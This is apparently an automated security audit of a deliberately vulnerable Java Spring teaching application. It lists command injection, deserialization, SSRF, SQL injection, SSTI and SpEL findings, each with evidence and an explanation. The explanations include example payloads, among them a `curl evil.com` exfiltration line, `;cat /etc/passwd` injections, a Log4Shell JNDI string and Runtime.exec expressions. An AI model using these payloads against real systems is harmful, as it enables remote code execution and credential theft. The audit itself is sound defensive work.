
## src/main/java/org/joychou/RMI/Server.java

### [MEDIUM] Unauthenticated RMI service exposed on default registry
- **File**: `src/main/java/org/joychou/RMI/Server.java:19`
- **CWE**: CWE-306
- **Evidence**:
```
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The server exports a remote object and binds it in a default RMI registry with no authentication, authorization, TLS, or network restriction. Any reachable client can look up `Hello` and invoke its remote methods; RMI also relies on Java serialization and is a known attack surface. The impact is limited by the simple `sayHello()` method, but the service is exposed without access control and should not be reachable from untrusted networks.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS command injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The user-controlled `filepath` query parameter is concatenated directly into a shell command string executed via `sh -c`. An attacker can supply `filepath=/tmp;cat /etc/passwd` (as shown in the javadoc) or `$(...)`/backtick payloads to execute arbitrary commands with the privileges of the application process, e.g. `/codeinject?filepath=x;id` or `/codeinject?filepath=$(curl evil.com/$(id))`. The endpoint is also unauthenticated, so any remote client can trigger it.

### [CRITICAL] OS command injection and SSRF via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` header is concatenated into a `curl` shell command. A request with `Host: hacked;cat /etc/passwd` (or `Host: $(id)`) executes arbitrary shell commands. Additionally, because the header is passed to `curl`, an attacker can use it to make the server issue requests to internal/arbitrary hosts (SSRF), e.g. `Host: http://169.254.169.254/latest/meta-data` style payloads, leaking internal services or cloud metadata.

### [MEDIUM] Shell command built by string concatenation despite filter (bypass-prone)
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```
String filterFilePath = SecurityUtil.cmdFilter(filepath);
...
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The endpoint relies on `SecurityUtil.cmdFilter` to sanitize input, but the filtered value is still concatenated into a shell command string executed via `sh -c`. If the filter is a blacklist (or misses shell metacharacters such as `$()`, backticks, `;`, `&`, `|`, newlines), the injection is still possible. The filter's correctness cannot be verified from this file, and the safe pattern (avoiding a shell entirely, e.g. `ProcessBuilder` with an argument array and no `sh -c`) is not used.

### [HIGH] Unauthenticated command-execution endpoints
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:24`
- **CWE**: CWE-306
- **Evidence**:
```
@GetMapping("/codeinject")
public String codeInject(String filepath) throws IOException {
```
- **Explanation**: None of the three endpoints (`/codeinject`, `/codeinject/host`, `/codeinject/sec`) declare any authentication or authorization requirement. Any unauthenticated remote client can invoke them and, combined with the injection flaws above, achieve arbitrary command execution on the host.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected Origin with credentialed CORS (`/cors/vuln/origin`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942 (Improper Authorization / CORS misconfiguration)
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
return info;
```
- **Explanation**: The endpoint echoes the request's `Origin` header back verbatim as `Access-Control-Allow-Origin` while also sending `Access-Control-Allow-Credentials: true`. Any website can make a cross-origin request with the victim's cookies attached; the browser will accept the response because the reflected origin matches. This lets an attacker read authenticated responses (and, combined with other endpoints, perform actions) on behalf of the victim. The endpoint is explicitly labeled `/vuln/origin`, confirming it is an intentional insecure pattern.

### [HIGH] Reflected Origin with credentialed CORS (`/cors/sec/checkOrigin`)
- **File**: `src/main/java/org/joychou/controller/Cors.java:113`
- **CWE**: CWE-942
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
return LoginUtils.getUserInfo2JsonStr(request);
```
- **Explanation**: The whitelist check only rejects origins for which `SecurityUtil.checkURL(origin)` returns null; any origin that passes the check is reflected back with credentials enabled. If `checkURL` is bypassable (e.g., substring/suffix matching, or null-handling quirks), an attacker-controlled origin is echoed with `Access-Control-Allow-Credentials: true`, exposing authenticated user data (`LoginUtils.getUserInfo2JsonStr(request)`) to cross-origin scripts. Additionally, when `Origin` is absent, `setHeader(..., null)` is called, which is invalid and can cause errors/undefined behavior. The endpoint returns the current user's info, making the CORS misconfiguration directly exploitable for data theft.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure deserialization of untrusted cookie data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no class filtering or allowlist. An attacker can supply a crafted serialized payload (e.g., a Commons-Collections gadget chain) in the cookie, and the server will instantiate and execute it, leading to arbitrary code execution. The endpoint is unauthenticated and reachable by anyone who can set a cookie.

### [CRITICAL] Jackson polymorphic deserialization with default typing enabled
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` causes Jackson to instantiate arbitrary classes named in the JSON payload. The `payload` parameter is attacker-controlled (request parameter), so an attacker can supply a JSON document that triggers gadget-chain deserialization (e.g., via known vulnerable classes on the classpath), achieving remote code execution. `enableDefaultTyping()` should never be used on untrusted input; `activateDefaultTyping` with a strict allowlist or disabling default typing entirely is required.

### [HIGH] Blacklist-based deserialization filter is bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-693
- **Evidence**:
```
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" endpoint relies on a blacklist (`AntObjectInputStream`) to reject dangerous classes. Blacklists are inherently incomplete — any gadget class not explicitly listed (or classes reachable via proxies/subclasses/aliases) can still be deserialized, so the protection is not reliable. An allowlist-based `ObjectInputFilter` (e.g., `ObjectInputFilter` with `accept()` for known-safe classes) is the correct approach.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Fastjson.java

### [SEVERITY] HIGH Insecure deserialization via fastjson `JSON.parseObject` on attacker-controlled input

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `/fastjson/deserialize` endpoint accepts an arbitrary `@RequestBody String` and passes it directly to `JSON.parseObject(params)` with no `Feature` restrictions and no safe-mode/auto-type disabling. Fastjson's default behavior auto-instantiates classes referenced by `@type` in the JSON, so an attacker can submit a crafted payload (e.g., the `TemplatesImpl` gadget chain shown in the file's own `main` method) to achieve arbitrary code execution on the server. The `main` method even demonstrates a working payload using `Feature.SupportNonPublicField`. The endpoint is unauthenticated and reachable by any client.

### [SEVERITY] HIGH Insecure deserialization via fastjson in `main` (hardcoded exploit payload)

- **File**: `src/main/java/org/joychou/controller/Fastjson.java:33`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
JSON.parseObject(payload, Feature.SupportNonPublicField);
```
- **Explanation**: The `main` method parses a hardcoded fastjson gadget payload with `Feature.SupportNonPublicField`, which enables deserialization of non-public fields and is a known RCE enabler. While this is in `main` rather than the request path, it confirms the vulnerable deserialization pattern and the presence of a working exploit chain in the codebase; any code path that reuses this pattern (or the endpoint above) is exploitable.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal / arbitrary file write via unsanitized original filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `file.getOriginalFilename()` is attacker-controlled and is concatenated directly onto `/tmp/` without normalization or validation. A filename such as `../../etc/cron.d/evil` (or `..\..\` on Windows) resolves outside `/tmp/`, letting an unauthenticated attacker write arbitrary bytes to any location writable by the application process (e.g., overwrite config files, cron jobs, or web-accessible files). The same pattern exists at line 144 in `uploadPicture`.

### [HIGH] Unrestricted arbitrary file upload with no validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:50`
- **CWE**: CWE-434
- **Evidence**:
```
@PostMapping("/upload")
public String singleFileUpload(@RequestParam("file") MultipartFile file,
                             RedirectAttributes redirectAttributes) {
    if (file.isEmpty()) {
        ...
    }
    byte[] bytes = file.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
    Files.write(path, bytes);
```
- **Explanation**: The `/upload` endpoint performs no suffix, MIME-type, or content validation at all — any file type (e.g., executable, JSP/HTML, scripts) is written to disk with the attacker-chosen name. Combined with the traversal above, this allows uploading and executing/serving attacker-controlled content.

### [MEDIUM] Path traversal via file suffix in temporary conversion file
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:178`
- **CWE**: CWE-22
- **Evidence**:
```
String suffix = fileName.substring(fileName.lastIndexOf("."));
UUID uuid = Generators.timeBasedGenerator().generate();
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
```
- **Explanation**: The suffix is derived from the attacker-controlled filename and is appended to the UUID path without sanitization. A filename like `x.png/../../tmp/evil` yields a suffix containing `/../`, so `randomFilePath` escapes `/tmp/` and `Files`/`FileOutputStream` writes attacker-controlled content to an arbitrary path. Additionally, `fileName.substring(fileName.lastIndexOf("."))` throws `StringIndexOutOfBoundsException` when the filename contains no `.`, causing an unhandled exception (DoS).

### [LOW] Shared mutable static state across requests (race condition)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```
private static String randomFilePath = "";
```
- **Explanation**: `randomFilePath` is a static field mutated per request in `convert()` and read in `uploadPicture()` (`deleteFile(randomFilePath)`). Concurrent uploads overwrite each other's path, causing files to be deleted at the wrong location or not deleted at all, and can delete files belonging to other requests.

_No vulnerabilities found._

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in a cookie but `HttpOnly` is never set, so client-side JavaScript can read `USER_COOKIE`. Any XSS in the application can exfiltrate the token and replay it as the authenticated user.

### [LOW] JWT cookie set without SameSite attribute
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-352
- **Evidence**:
```
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: No `SameSite` attribute is set on the cookie, so the token cookie may be sent with cross-site requests in browsers/contexts that do not default to strict/Lax behavior, increasing CSRF exposure for cookie-authenticated endpoints.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Unsanitized user input passed to vulnerable Log4j logger (JNDI injection / Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-917 (Improper Neutralization of Special Elements used in a Command)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly to `logger.error(token)`. With a vulnerable Log4j version (e.g., 2.x before the fix), the message is interpreted as a lookup expression, so a request such as `/log4j?token=${jndi:ldap://attacker-host/...}` triggers server-side JNDI lookup, enabling remote code execution, internal network access, or data exfiltration. The same pattern is repeated in `main` (line 26) with a hardcoded JNDI payload. The fix is to upgrade Log4j to a patched version and/or never pass untrusted input as a log message template (use parameterized logging, e.g., `logger.error("token={}", token)`).

### [LOW] Hardcoded JNDI payload in `main`
- **File**: `src/main/java/org/joychou/controller/Log4j.java:25`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
String poc = "${jndi:ldap://127.0.0.1:1389/0iun75}";
logger.error(poc);
```
- **Explanation**: The `main` method logs a hardcoded JNDI lookup string, which will trigger the same vulnerable lookup path when executed. It should not be present in production code; it is a proof-of-concept that can cause unintended outbound connections or code execution.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unauthenticated arbitrary file read via path traversal (`/path_traversal/vul`)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
```
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File(imgFile)` / `Paths.get(imgFile)` with no validation, canonicalization, or allow-listing. An attacker can request `/path_traversal/vul?filepath=../../../../../etc/passwd` (or an absolute path) and receive the file contents base64-encoded in the response. This exposes arbitrary readable files (credentials, config, source, `/etc/passwd`, etc.) to any unauthenticated client.

### [MEDIUM] `/path_traversal/sec` relies on an unverifiable filter and inconsistent validation
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:31`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
if (SecurityUtil.pathFilter(filepath) == null) {
    logger.info("Illegal file path: " + filepath);
    return "Bad boy. Illegal file path.";
}
return getImgBase64(filepath);
```
- **Explanation**: The "secure" endpoint gates on `SecurityUtil.pathFilter(filepath) == null`, but the filter's contract is not visible in this file and the check is inverted-by-convention (blocking only when the filter returns null). If `pathFilter` returns a non-null value for paths it does not actually reject, or if it does not canonicalize/resolve `..` segments, the endpoint is bypassable. Additionally, `getImgBase64` itself performs no validation, so any path that slips past the filter is read and returned. The endpoint should canonicalize the path and verify it stays within an allowed base directory rather than trusting a null-check on an external filter.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Unauthenticated arbitrary expression execution leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code) / CWE-95
- **Evidence**:
```
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The `/vuln1` endpoint takes the raw request body and passes it directly to `ExpressRunner.execute(...)` with no security restrictions (no `setForbidInvokeSecurityRiskMethods(true)`, no `addSecureMethod` allowlist). QLExpress evaluates the expression and can invoke arbitrary Java methods, including class loading and reflection (e.g., the documented `classLoader.loadClass('Hello').newInstance()` pattern). An unauthenticated remote attacker can POST a crafted expression to `/vuln1` and achieve arbitrary code execution / RCE on the server. The response body also reflects the result, enabling direct exploitation and data exfiltration.

### [HIGH] Global static security configuration is set but never reset, and is not enforced on the vulnerable endpoint
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:36`
- **CWE**: CWE-732 / CWE-16 (Incorrect default permissions / insecure configuration)
- **Evidence**:
```
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
// Can only call java.lang.String#length()
QLExpressRunStrategy.addSecureMethod(String.class, "length");
```
- **Explanation**: `QLExpressRunStrategy` is a process-wide static configuration. The `/sec` endpoint mutates this global state (forbidding risky methods and allowing only `String#length`) but never restores it. Because `/vuln1` does not set or reset this state, the security posture of the endpoint depends on request ordering: after any `/sec` request, `/vuln1` may be inadvertently restricted, and conversely the intended secure behavior is not guaranteed for `/vuln1` at all. More importantly, `/vuln1` remains fully unrestricted regardless of this global state, so the "secure" path is not actually enforced where it is needed. This is a fragile, non-thread-safe, order-dependent configuration that must not be relied upon for isolation between endpoints.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Remote command execution via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` parameter is passed directly to `Runtime.exec()` with no validation or sanitization. Any unauthenticated HTTP client can hit `/rce/runtime/exec?cmd=<arbitrary command>` and execute arbitrary shell commands on the server with the application's privileges, and read the output in the response body.

### [CRITICAL] Remote command execution via ProcessBuilder with shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: The user-supplied `cmd` is passed to `/bin/sh -c`, giving full shell command injection. An attacker can run arbitrary commands (e.g., `/rce/ProcessBuilder?cmd=whoami`) and read the output in the response.

### [CRITICAL] Remote code execution via JS engine load()
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a `load()` call evaluated by the Nashorn JS engine. An attacker can supply a URL to a remote script (or a crafted string) that executes arbitrary Java/JS code in the server process, e.g. `/rce/jscmd?jsurl=http://attacker/evil.js`.

### [CRITICAL] Unsafe YAML deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` uses the default (unsafe) constructor, so `y.load(content)` instantiates arbitrary Java objects from attacker-controlled YAML. A crafted payload (e.g., a `!!javax.script.ScriptEngineManager` / `URLClassLoader` chain) achieves remote code execution. Note the sibling endpoint `/sec/yarm` correctly uses `SafeConstructor`.

### [CRITICAL] Arbitrary code execution via GroovyShell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The `content` parameter is evaluated directly by a Groovy shell. Any unauthenticated caller can execute arbitrary Groovy/Java code, e.g. `/rce/groovy?content="open -a Calculator".execute()`.

### [LOW] Unauthenticated endpoints / no access control
- **File**: `src/main/java/org/joychou/controller/Rce.java:27`
- **CWE**: CWE-284
- **Evidence**:
```
@RestController
@RequestMapping("/rce")
public class Rce {
```
- **Explanation**: The controller exposes all dangerous endpoints (`/rce/runtime/exec`, `/rce/ProcessBuilder`, `/rce/jscmd`, `/rce/vuln/yarm`, `/rce/groovy`) with no authentication, authorization, or rate limiting. Combined with the injection flaws above, any network-reachable client can trigger code execution.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL injection via string concatenation in JDBC endpoint
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement executed via `Statement`. An attacker can inject arbitrary SQL (e.g., `joychou' OR '1'='1`) to bypass the filter and dump the entire `users` table, including passwords, which are returned in the response body (`res_pwd`).

### [CRITICAL] SQL injection via incorrectly used PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The SQL is built by concatenating the attacker-controlled `username` before being passed to `prepareStatement`, so the prepared statement provides no protection. Injection payloads such as `joychou' or 'a'='a` execute arbitrary SQL and return all usernames/passwords.

### [CRITICAL] SQL injection in MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The `username` parameter is passed to a mapper method documented as vulnerable (`select * from users where username = 'joychou' or '1'='1'`). Injection via `username=joychou' or '1'='1` returns all users, exposing credentials.

### [CRITICAL] SQL injection in MyBatis mapper via LIKE pattern (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The mapper builds `select * from users where username like '%joychou' or '1'='1%'` from the raw parameter. Injection via `username=joychou' or '1'='1` bypasses the LIKE filter and returns all users.

### [CRITICAL] SQL injection in MyBatis ORDER BY clause (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is concatenated into the ORDER BY clause (`select * from users order by id desc-- asc`). An attacker can inject arbitrary SQL via `sort=id desc--`, enabling data extraction and manipulation.

### [HIGH] Sensitive credential disclosure in API responses
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The `/jdbc/vuln`, `/jdbc/sec`, and `/jdbc/ps/vuln` endpoints return plaintext usernames and passwords in the HTTP response body to any unauthenticated caller, exposing all stored credentials.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Unauthenticated SSRF via URLConnection (`/ssrf/urlConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The endpoint passes the user-supplied `url` directly to `HttpUtils.URLConnection` with no protocol allowlist or SSRF hook (unlike the `/sec` variant). The javadoc itself documents `file:///etc/passwd` as a valid target, so an unauthenticated attacker can read local files and reach internal services via `file:`, `http:`, `ftp:`, etc.

### [HIGH] Unauthenticated SSRF / local file read via `openStream` (`/ssrf/openStream`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
```
- **Explanation**: No protocol validation or SSRF hook is applied. `new URL(url).openStream()` follows the documented `file:///etc/passwd` pattern, letting an unauthenticated attacker read arbitrary local files (and internal HTTP endpoints) and stream the contents back in the response body.

### [HIGH] Unauthenticated SSRF via HttpURLConnection (`/ssrf/HttpURLConnection/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: No SSRF protection is applied; the attacker-controlled URL is fetched server-side, enabling internal network access and response-content exfiltration.

### [HIGH] Unauthenticated SSRF via HttpAsyncClients (`/ssrf/HttpSyncClients/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: No SSRF check or hook; the attacker-controlled URL is fetched server-side, enabling internal network access and response-content exfiltration.

### [HIGH] Unauthenticated SSRF via RestTemplate (`/ssrf/restTemplate/vuln1` and `/ssrf/restTemplate/vuln2`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints forward the attacker-supplied URL to the service layer with no protocol validation or SSRF hook, allowing server-side requests to arbitrary internal hosts and exfiltration of the response.

### [HIGH] Unauthenticated SSRF via Hutool HttpUtil (`/ssrf/hutool/vuln`)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: No SSRF protection; `HttpUtil.get(url)` fetches the attacker-controlled URL server-side, enabling internal network access and response-content exfiltration.

### [HIGH] DNS-rebinding SSRF via `/ssrf/dnsrebind/vuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint globally sets the negative DNS cache TTL to 0 (a JVM-wide side effect) and only checks the URL without following redirects, so an attacker can use a rebinding domain that resolves to an internal address after the check, bypassing the SSRF validation and reaching internal services.

### [MEDIUM] Unauthenticated SSRF via `/ssrf/openStream` content-disposition header derived from URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123`
- **CWE**: CWE-113
- **Evidence**:
```
String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
// download
response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived from the attacker-controlled URL and placed into a response header without sanitization; a crafted URL containing CR/LF or header-significant characters can corrupt the response headers (response splitting / header injection) in addition to the SSRF above.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Unauthenticated Velocity SSTI leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` request parameter is passed directly to `Velocity.evaluate(...)`, which evaluates attacker-controlled Velocity/Java reflection expressions. An unauthenticated caller can supply a template that invokes Java methods such as `java.lang.Runtime.exec(...)`, achieving arbitrary command execution on the application host. The endpoint also returns no output, but the side effects are sufficient for exploitation.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL injection leading to remote code execution (vuln1)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The `value` request parameter is parsed directly as a SpEL expression and evaluated with the default evaluation context, which permits arbitrary type references and method calls. An unauthenticated attacker can supply an expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute arbitrary commands on the server.

### [CRITICAL] SpEL injection leading to remote code execution (vuln2)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94 (Improper Control of Generation of Code)
- **Evidence**:
```
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();   // response
}
```
- **Explanation**: User-controlled input is parsed with `TemplateParserContext` and evaluated against a `StandardEvaluationContext`, which allows full SpEL evaluation including `T(...)` type references and method invocation. An attacker can submit a template expression (e.g. `#{T(java.lang.Runtime).getRuntime().exec('...')}`) to achieve arbitrary code execution and read results via the response.

Note: the `spel/sec` endpoint uses `SimpleEvaluationContext.forReadOnlyDataBinding()`, which restricts evaluation to read-only data binding and is not exploitable in the same way; it is not reported.

## src/main/java/org/joychou/controller/URLRedirect.java

